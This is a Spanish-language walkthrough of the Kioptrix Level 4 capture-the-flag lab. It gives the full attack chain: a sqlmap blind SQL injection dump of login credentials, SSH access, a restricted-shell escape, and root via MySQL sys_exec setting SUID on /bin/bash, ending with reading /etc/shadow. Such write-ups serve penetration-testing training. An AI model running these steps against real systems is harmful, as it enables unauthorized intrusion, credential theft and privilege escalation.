# Kioptrix Level 4 — Writeup

**Dificultad:** Principiante-Intermedio  
**SO objetivo:** Ubuntu 8.04 Hardy Heron  
**Técnicas:** SQL Injection (sqlmap), SSH, lshell escape, MySQL UDF como root, SUID bash  

## Resumen

Vector de entrada: SQLi blind en login (`mypassword`) → dump tabla `members` con credenciales → SSH como `john` → escape de lshell restringida → MySQL corriendo como root sin contraseña → `sys_exec` para setear SUID en `/bin/bash` → root.

## Entorno

| Dato | Valor |
|------|-------|
| IP objetivo | 192.168.56.105 |
| IP atacante | 192.168.56.101 |
| OS objetivo | Ubuntu 8.04 Hardy Heron |
| Stack web | Apache 2.2.8, PHP 5.2.4, MySQL 5.0.51a |

## 1. Reconocimiento

```bash
nmap -sV 192.168.56.105
```

Servicios: 22/tcp SSH, 80/tcp HTTP, 139/tcp y 445/tcp Samba.

## 2. SQL Injection — Login form

El campo `mypassword` es vulnerable a SQLi blind.

```bash
sqlmap -u "http://192.168.56.105/checklogin.php" \
  --data="myusername=admin&mypassword=test&Submit=Login" \
  -p mypassword -D members -T members --dump --batch
```

Credenciales obtenidas:

| usuario | contraseña |
|---------|-----------|
| john | MyNameIsJohn |
| robert | ADGAdsafdfwt4gadfga== |

## 3. Acceso SSH + escape lshell

```bash
ssh -oHostKeyAlgorithms=+ssh-rsa john@192.168.56.105
```

Password: `MyNameIsJohn`

El usuario john está en lshell (shell restringida). Escape:

```bash
echo os.system('/bin/bash')
```

## 4. Escalada de Privilegios — MySQL como root

MySQL corre como root sin contraseña:

```bash
ps aux | grep mysql   # confirma root corriendo mysqld
mysql -u root
```

Dentro de MySQL, setear SUID en /bin/bash:

```sql
select sys_exec('chmod u+s /bin/bash');
exit
```

```bash
/bin/bash -p
```

**Resultado:** `uid=1001(john) euid=0(root)`

## 5. Post-explotación

```bash
id       → uid=1001(john) euid=0(root)
whoami   → root
cat /etc/shadow  → hashes del sistema obtenidos
```

## Lecciones aprendidas

- SQLi blind es más lenta que error-based pero igualmente efectiva con sqlmap.
- lshell se escapa via Python os.system() — siempre verificar si Python está disponible.
- MySQL corriendo como root sin contraseña = escalada directa via sys_exec().
- SUID en /bin/bash con `-p` preserva el euid root.
- Ctrl+Z suspende procesos en lugar de terminarlos — usar `exit` para salir limpio.

## Referencias

- https://www.vulnhub.com/entry/kioptrix-level-13-4,25/
- https://gtfobins.github.io/gtfobins/bash/#suid
